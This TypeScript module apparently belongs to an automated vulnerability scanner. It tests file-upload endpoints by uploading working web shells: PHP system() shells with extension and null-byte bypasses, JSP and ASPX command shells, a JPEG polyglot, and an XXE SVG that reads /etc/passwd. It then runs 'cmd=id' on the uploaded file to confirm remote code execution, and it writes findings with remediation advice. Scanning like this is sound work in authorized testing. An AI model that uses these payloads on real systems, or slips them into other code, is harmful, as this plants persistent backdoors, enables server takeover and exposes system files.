import { BaseVulnAgent } from '../shared/base-vuln-agent';
import type { AgentDependencies } from '../../orchestrator/src/agent-spawner';
import type { AgentOutput, Finding, HttpRequest, HttpResponse } from '../shared/types/common';
import type { CompressedState } from '../shared/types/scan-state';

export interface FileUploadTarget {
  request: HttpRequest;
  file_field: string;
  content_type_field?: string;
  upload_url_pattern?: RegExp;
}

const WEBSHELL_PAYLOADS: Record<string, { filename: string; content: string; content_type: string }> = {
  php_direct:      { filename: 'shell.php',      content: '<?php system($_GET["cmd"]); ?>', content_type: 'application/x-php' },
  php_double:      { filename: 'shell.php.jpg',  content: '<?php system($_GET["cmd"]); ?>', content_type: 'image/jpeg' },
  php_null_byte:   { filename: 'shell.php%00.jpg', content: '<?php system($_GET["cmd"]); ?>', content_type: 'image/jpeg' },
  php_case:        { filename: 'shell.pHp',      content: '<?php system($_GET["cmd"]); ?>', content_type: 'image/jpeg' },
  phar:            { filename: 'shell.phar',     content: '<?php system($_GET["cmd"]); ?>', content_type: 'image/jpeg' },
  phtml:           { filename: 'shell.phtml',    content: '<?php system($_GET["cmd"]); ?>', content_type: 'image/jpeg' },
  jsp:             { filename: 'shell.jsp',      content: '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>', content_type: 'application/octet-stream' },
  aspx:            { filename: 'shell.aspx',     content: '<%@ Page Language="C#" %><% Response.Write(System.Diagnostics.Process.Start("cmd",Request["c"])); %>', content_type: 'application/octet-stream' },
  polyglot_jpeg:   { filename: 'shell.jpg',      content: '\xFF\xD8\xFF\xE0<?php system($_GET["cmd"]); ?>', content_type: 'image/jpeg' },
  xxe_svg:         { filename: 'shell.svg',      content: '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>', content_type: 'image/svg+xml' },
};

const UPLOAD_DIRS = [
  '/uploads/', '/files/', '/media/', '/assets/', '/tmp/',
  '/wp-content/uploads/', '/storage/', '/public/uploads/',
];

export class VulnFileUploadAgent extends BaseVulnAgent {
  readonly agent_id = 'vuln-fileupload';

  constructor(private targets: FileUploadTarget[]) {
    super();
  }

  async run(_context: CompressedState, deps: AgentDependencies): Promise<AgentOutput> {
    const started = Date.now();
    const findings: Finding[] = [];

    for (const target of this.targets) {
      for (const [label, payload] of Object.entries(WEBSHELL_PAYLOADS)) {
        try {
          const resp = await this.upload_multipart(deps, target, payload);

          // 업로드 성공 (2xx) 시 추가 검증
          if (resp.status < 300) {
            const upload_url = this.extract_upload_url(resp) ?? (await this.guess_upload_url(deps, target, payload.filename));
            if (upload_url && (await this.try_execute_shell(deps, upload_url))) {
              findings.push(
                this.make_finding({
                  category: 'FILE_UPLOAD',
                  confidence: 0.98,
                  severity: 'CRITICAL',
                  title: `File Upload → Webshell (${label})`,
                  description: `업로드된 ${payload.filename} 가 실행되어 RCE 가능`,
                  cwe: 'CWE-434',
                  payload: label,
                  evidence: {
                    blackbox: {
                      request: target.request,
                      response: resp,
                      timing_ms: resp.timing_ms,
                    },
                  },
                  remediation: '업로드 파일 확장자 allowlist, MIME 검증, 업로드 디렉토리 실행 권한 제거',
                  owasp_category: 'A01:2021 - Broken Access Control',
                }),
              );
              break; // 이 타겟 완료
            }

            // 업로드는 됐지만 실행 확인 안 됨 (Medium)
            findings.push(
              this.make_finding({
                category: 'FILE_UPLOAD',
                confidence: 0.65,
                severity: 'MEDIUM',
                title: `Suspicious File Upload Accepted (${label})`,
                description: `${payload.filename} 업로드 수락됨. 실행 경로 확인 필요.`,
                cwe: 'CWE-434',
                payload: label,
                evidence: {
                  blackbox: {
                    request: target.request,
                    response: resp,
                    timing_ms: resp.timing_ms,
                  },
                },
                remediation: '업로드 파일 재검증 및 실행 차단',
              }),
            );
          }
        } catch (err) {
          this.logger.debug({
            message: 'upload probe 실패',
            variant: label,
            error: err instanceof Error ? err.message : String(err),
          });
        }
      }
    }

    return this.build_output(
      `VULN-FILEUPLOAD: ${findings.length}개 발견`,
      findings,
      ['FILE_UPLOAD'],
      started,
    );
  }

  private async upload_multipart(
    deps: AgentDependencies,
    target: FileUploadTarget,
    payload: { filename: string; content: string; content_type: string },
  ): Promise<HttpResponse> {
    const boundary = '----dmassBoundary' + Math.random().toString(36).slice(2, 10);
    const body =
      `--${boundary}\r\n` +
      `Content-Disposition: form-data; name="${target.file_field}"; filename="${payload.filename}"\r\n` +
      `Content-Type: ${payload.content_type}\r\n\r\n` +
      `${payload.content}\r\n` +
      `--${boundary}--\r\n`;

    return deps.coordinator.execute(this.agent_id, {
      ...target.request,
      headers: {
        ...target.request.headers,
        'Content-Type': `multipart/form-data; boundary=${boundary}`,
      },
      body,
    });
  }

  private extract_upload_url(resp: HttpResponse): string | null {
    try {
      const obj = JSON.parse(resp.body) as Record<string, unknown>;
      for (const key of ['url', 'path', 'location', 'filename', 'file_url']) {
        const v = obj[key];
        if (typeof v === 'string') return v;
      }
    } catch {
      // ignore
    }
    const loc = resp.headers['location'];
    return loc ?? null;
  }

  private async guess_upload_url(
    deps: AgentDependencies,
    target: FileUploadTarget,
    filename: string,
  ): Promise<string | null> {
    try {
      const base = new URL(target.request.url);
      for (const dir of UPLOAD_DIRS) {
        const guess = `${base.origin}${dir}${filename}`;
        const resp = await deps.coordinator.execute(this.agent_id, {
          method: 'GET',
          url: guess,
          headers: {},
        });
        if (resp.status === 200) return guess;
      }
    } catch {
      // ignore
    }
    return null;
  }

  private async try_execute_shell(deps: AgentDependencies, upload_url: string): Promise<boolean> {
    try {
      const url = `${upload_url}${upload_url.includes('?') ? '&' : '?'}cmd=id`;
      const resp = await deps.coordinator.execute(this.agent_id, {
        method: 'GET',
        url,
        headers: {},
      });
      return /uid=\d+.*gid=\d+/.test(resp.body);
    } catch {
      return false;
    }
  }
}
